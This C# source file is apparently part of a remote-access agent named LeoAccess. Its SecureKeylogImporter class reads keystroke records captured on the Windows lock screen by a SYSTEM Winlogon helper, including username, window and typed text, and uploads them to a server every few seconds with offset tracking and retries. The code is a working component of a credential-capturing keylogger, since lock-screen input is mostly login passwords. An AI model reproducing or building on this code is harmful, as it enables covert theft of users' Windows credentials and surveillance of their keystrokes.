using System.IO;
using System.Text;
using System.Text.Json;
using LeoAccess.Contracts.Devices;

namespace LeoAccess.Host.Agent;

/// <summary>
/// Uploads keylog records produced by the SYSTEM Winlogon helper. The helper writes a shared
/// JSONL file because it has no device token; the per-user Agent owns uploads and retries.
/// </summary>
internal sealed class SecureKeylogImporter : IDisposable
{
    private static readonly JsonSerializerOptions Json = new(JsonSerializerDefaults.Web);
    private readonly Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> _upload;
    private readonly AgentLogger _log;
    private readonly string _path;
    private readonly string _offsetPath;
    private readonly CancellationTokenSource _cts = new();
    private Task? _loop;

    public SecureKeylogImporter(AgentConfigStore store, Func<IReadOnlyList<KeylogEntryDto>, Task<bool>> upload, AgentLogger log)
    {
        _upload = upload;
        _log = log;
        _path = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
            "LeoAccess",
            "secure-keylog.jsonl");
        _offsetPath = Path.Combine(store.RootDir, "secure-keylog.offset");
    }

    public void Start()
    {
        if (!OperatingSystem.IsWindows() || _loop is not null)
            return;
        _loop = Task.Run(() => RunAsync(_cts.Token));
    }

    private async Task RunAsync(CancellationToken ct)
    {
        long offset = ReadOffset();
        while (!ct.IsCancellationRequested)
        {
            try
            {
                if (File.Exists(_path))
                {
                    var length = new FileInfo(_path).Length;
                    if (length < offset)
                        offset = 0;
                    if (length > offset)
                    {
                        string[] lines;
                        using (var stream = new FileStream(_path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                        {
                            stream.Seek(offset, SeekOrigin.Begin);
                            using var reader = new StreamReader(stream, Encoding.UTF8, leaveOpen: true);
                            var text = await reader.ReadToEndAsync(ct).ConfigureAwait(false);
                            offset = stream.Position;
                            lines = text.Split('\n', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries);
                        }

                        var entries = new List<KeylogEntryDto>();
                        foreach (var line in lines)
                        {
                            try
                            {
                                var parsed = JsonSerializer.Deserialize<SecureDesktopKeylogLine>(line, Json);
                                if (parsed is not null && !string.IsNullOrWhiteSpace(parsed.Text))
                                {
                                    entries.Add(new KeylogEntryDto(
                                        parsed.At == default ? DateTimeOffset.UtcNow : parsed.At,
                                        parsed.Text,
                                        string.IsNullOrWhiteSpace(parsed.Window) ? "Windows Lock Screen" : parsed.Window));
                                }
                            }
                            catch
                            {
                                // Ignore a partial line; the next pass starts after the complete offset.
                            }
                        }

                        if (entries.Count > 0)
                        {
                            if (await _upload(entries).ConfigureAwait(false))
                            {
                                WriteOffset(offset);
                                _log.Info($"Uploaded {entries.Count} secure-desktop keylog entry(ies).");
                            }
                            else
                            {
                                offset = ReadOffset();
                            }
                        }
                    }
                }
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested)
            {
                break;
            }
            catch (Exception ex)
            {
                _log.Warn($"Secure keylog import failed: {ex.Message}");
            }

            try
            {
                await Task.Delay(TimeSpan.FromSeconds(5), ct).ConfigureAwait(false);
            }
            catch (OperationCanceledException)
            {
                break;
            }
        }
    }

    private long ReadOffset()
    {
        try
        {
            return File.Exists(_offsetPath) && long.TryParse(File.ReadAllText(_offsetPath), out var value)
                ? Math.Max(0, value)
                : 0;
        }
        catch
        {
            return 0;
        }
    }

    private void WriteOffset(long offset)
    {
        try
        {
            Directory.CreateDirectory(Path.GetDirectoryName(_offsetPath)!);
            File.WriteAllText(_offsetPath, offset.ToString(System.Globalization.CultureInfo.InvariantCulture));
        }
        catch
        {
        }
    }

    public void Dispose()
    {
        _cts.Cancel();
        try { _loop?.Wait(TimeSpan.FromSeconds(2)); } catch { }
        _cts.Dispose();
    }

    private sealed record SecureDesktopKeylogLine(
        DateTimeOffset At,
        string Window,
        string Username,
        string Text,
        string Source);
}
